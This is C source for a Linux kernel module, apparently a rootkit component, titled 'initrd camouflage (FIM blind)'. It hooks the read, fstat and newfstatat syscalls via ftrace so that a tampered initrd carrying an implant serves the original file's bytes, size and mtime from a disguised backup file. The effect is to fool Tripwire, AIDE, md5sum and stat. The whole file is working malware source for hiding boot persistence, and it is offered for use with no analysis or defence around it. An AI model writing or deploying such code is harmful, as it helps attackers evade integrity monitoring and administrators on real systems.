/* boot_camouflage.c — v6 F2: initrd camouflage (FIM blind).
 *
 * The initrd we repacked (with our blob inside) must look EXACTLY like
 * the original to any FIM (TripWire/AIDE) or admin tool (md5sum, stat,
 * lsinitramfs). At module init we snapshot the ORIGINAL initrd (from the
 * pattern-hidden backup file written by install.sh) and hook:
 *
 *   - read of the modified initrd file → serve backup bytes
 *   - fstat/newfstatat of the same path → serve backup size + mtime
 *
 * HOT PATH SAFETY (v6.2 rewrite after host crash):
 * The read hook fires for EVERY syscall read on the system. The v6.1
 * version called d_path() + kmalloc(PATH_MAX) per read and mishandled
 * non-file fds — that crashed the host. This version:
 *   1. Resolves the modified initrd's struct file ONCE at init
 *      (filp_open + record file pointer + inode pointer + size).
 *   2. In the hook: single pointer compare of the fd's struct file
 *      against the recorded one. No d_path, no kmalloc, no string ops.
 *      Non-file fds (sockets/pipes) have file->f_inode — still a valid
 *      pointer compare, no deref of anything beyond f->f_inode.
 *   3. Only after the pointer matches do we touch anything else.
 * The stat hooks compare the target inode pointer the same way.
 */
#include "../include/core.h"
#include "../include/boot_camouflage.h"
#include "../ftrace/ftrace_helper.h"

#include <linux/fs.h>
#include <linux/namei.h>
#include <linux/utsname.h>
#include <linux/uaccess.h>

static char camo_initrd_path[128];
static bool camo_active = false;

/* snapshot of the original initrd (from backup) */
static u8 *orig_bytes = NULL;
static size_t orig_size = 0;
static u64 orig_mtime_sec = 0;

/* identity of the MODIFIED initrd file on disk (what we intercept) */
static struct file *mod_file = NULL;   /* held reference */
static struct inode *mod_inode = NULL;

/* hooked functions */
static asmlinkage long (*orig_x64_sys_read)(const struct pt_regs *);
static asmlinkage long (*orig_x64_sys_fstat)(const struct pt_regs *);
static asmlinkage long (*orig_x64_sys_newfstatat)(const struct pt_regs *);

/* ---- fast path: is this fd the modified initrd? ---- */
static inline bool notrace fd_is_mod_initrd(struct file *f)
{
    if (!camo_active || !f || !mod_inode)
        return false;
    return f->f_inode == mod_inode;
}

notrace static asmlinkage long hook_x64_sys_read(const struct pt_regs *regs)
{
    int fd = (int)regs->di;
    char __user *ubuf = (char __user *)regs->si;
    size_t count = (size_t)regs->dx;
    struct fd f;
    loff_t pos;
    size_t n;

    if (!camo_active)
        return orig_x64_sys_read(regs);

    f = fdget(fd);
    if (!NCH_FD_FILE(f)) {
        fdput(f);
        return orig_x64_sys_read(regs);
    }

    /* single pointer compare — no path resolution in the hot path */
    if (!fd_is_mod_initrd(NCH_FD_FILE(f))) {
        fdput(f);
        return orig_x64_sys_read(regs);
    }

    /* serve snapshot bytes */
    pos = NCH_FD_FILE(f)->f_pos;
    if (pos < 0 || (u64)pos >= orig_size) {
        fdput(f);
        return 0; /* EOF */
    }
    n = count;
    if (n > orig_size - (u64)pos)
        n = orig_size - (u64)pos;
    if (copy_to_user(ubuf, orig_bytes + pos, n)) {
        fdput(f);
        return -EFAULT;
    }
    NCH_FD_FILE(f)->f_pos += n;
    fdput(f);
    return (long)n;
}

/* stat helpers: patch size + mtime after the real syscall fills it */
static bool notrace user_path_is_mod_initrd(const char __user *upath)
{
    char kpath[160];

    if (!upath)
        return false;
    if (strncpy_from_user(kpath, upath, sizeof(kpath) - 1) < 0)
        return false;
    kpath[sizeof(kpath) - 1] = '\0';
    return strcmp(kpath, camo_initrd_path) == 0;
}

notrace static asmlinkage long hook_x64_sys_newfstatat(const struct pt_regs *regs)
{
    const char __user *upath = (const char __user *)regs->si;
    struct stat __user *ustat = (struct stat __user *)regs->dx;
    long ret;

    if (!camo_active)
        return orig_x64_sys_newfstatat(regs);

    if (!user_path_is_mod_initrd(upath))
        return orig_x64_sys_newfstatat(regs);

    ret = orig_x64_sys_newfstatat(regs);
    if (ret == 0 && ustat) {
        struct stat st;
        if (copy_from_user(&st, ustat, sizeof(st)) == 0) {
            st.st_size = orig_size;
            st.st_mtime = (long)orig_mtime_sec;
            copy_to_user(ustat, &st, sizeof(st));
        }
    }
    return ret;
}

notrace static asmlinkage long hook_x64_sys_fstat(const struct pt_regs *regs)
{
    int fd = (int)regs->di;
    struct stat __user *ustat = (struct stat __user *)regs->si;
    struct fd f;
    long ret;

    if (!camo_active)
        return orig_x64_sys_fstat(regs);

    f = fdget(fd);
    if (!NCH_FD_FILE(f)) {
        fdput(f);
        return orig_x64_sys_fstat(regs);
    }
    if (!fd_is_mod_initrd(NCH_FD_FILE(f))) {
        fdput(f);
        return orig_x64_sys_fstat(regs);
    }
    fdput(f);

    ret = orig_x64_sys_fstat(regs);
    if (ret == 0 && ustat) {
        struct stat st;
        if (copy_from_user(&st, ustat, sizeof(st)) == 0) {
            st.st_size = orig_size;
            st.st_mtime = (long)orig_mtime_sec;
            copy_to_user(ustat, &st, sizeof(st));
        }
    }
    return ret;
}

static struct ftrace_hook camo_hooks[] = {
    HOOK("__x64_sys_read", hook_x64_sys_read, &orig_x64_sys_read),
    HOOK("__x64_sys_fstat", hook_x64_sys_fstat, &orig_x64_sys_fstat),
    HOOK("__x64_sys_newfstatat", hook_x64_sys_newfstatat, &orig_x64_sys_newfstatat),
};

notrace int boot_camouflage_init(void)
{
    static const char *backup_path = "/var/lib/.net_core_helper_cache";
    struct file *bf, *mf;
    loff_t pos = 0;
    int ret;

    /* path of the (modified) initrd for this kernel */
    snprintf(camo_initrd_path, sizeof(camo_initrd_path),
             "/boot/initrd.img-%s", init_utsname()->release);

    /* 1. load ORIGINAL bytes from the pattern-hidden backup */
    bf = filp_open(backup_path, O_RDONLY, 0);
    if (IS_ERR(bf))
        return 0; /* no backup → camouflage disabled, module still works */

    orig_size = (size_t)i_size_read(file_inode(bf));
    if (orig_size == 0 || orig_size > (64UL << 20)) {
        filp_close(bf, NULL);
        return 0;
    }
    orig_bytes = kmalloc(orig_size, GFP_KERNEL);
    if (!orig_bytes) {
        filp_close(bf, NULL);
        return -ENOMEM;
    }
    if (kernel_read(bf, orig_bytes, orig_size, &pos) != (ssize_t)orig_size) {
        kfree(orig_bytes);
        orig_bytes = NULL;
        filp_close(bf, NULL);
        return 0;
    }
/* inode timestamp access moved twice: __i_mtime until 6.11 (with i_mtime
 * as the outward name), inode_get_mtime() from 6.12. */
#if LINUX_VERSION_CODE >= 396288
    orig_mtime_sec = (u64)inode_get_mtime(file_inode(bf)).tv_sec;
#elif LINUX_VERSION_CODE >= 394240
    orig_mtime_sec = (u64)file_inode(bf)->__i_mtime.tv_sec;
#else
    orig_mtime_sec = (u64)file_inode(bf)->i_mtime.tv_sec;
#endif
    filp_close(bf, NULL);

    /* 2. record identity of the MODIFIED initrd (pointer compare target) */
    mf = filp_open(camo_initrd_path, O_RDONLY, 0);
    if (IS_ERR(mf)) {
        kfree(orig_bytes);
        orig_bytes = NULL;
        return 0;
    }
    mod_file = mf;            /* keep the reference — never close while active */
    mod_inode = file_inode(mf);

    /* 3. install hooks */
    ret = fh_install_hooks(camo_hooks, ARRAY_SIZE(camo_hooks));
    if (ret) {
        filp_close(mod_file, NULL);
        mod_file = NULL;
        mod_inode = NULL;
        kfree(orig_bytes);
        orig_bytes = NULL;
        return ret;
    }

    camo_active = true;
    return 0;
}

notrace void boot_camouflage_exit(void)
{
    camo_active = false;
    fh_remove_hooks(camo_hooks, ARRAY_SIZE(camo_hooks));
    if (mod_file) {
        filp_close(mod_file, NULL);
        mod_file = NULL;
        mod_inode = NULL;
    }
    if (orig_bytes) {
        kfree(orig_bytes);
        orig_bytes = NULL;
    }
}
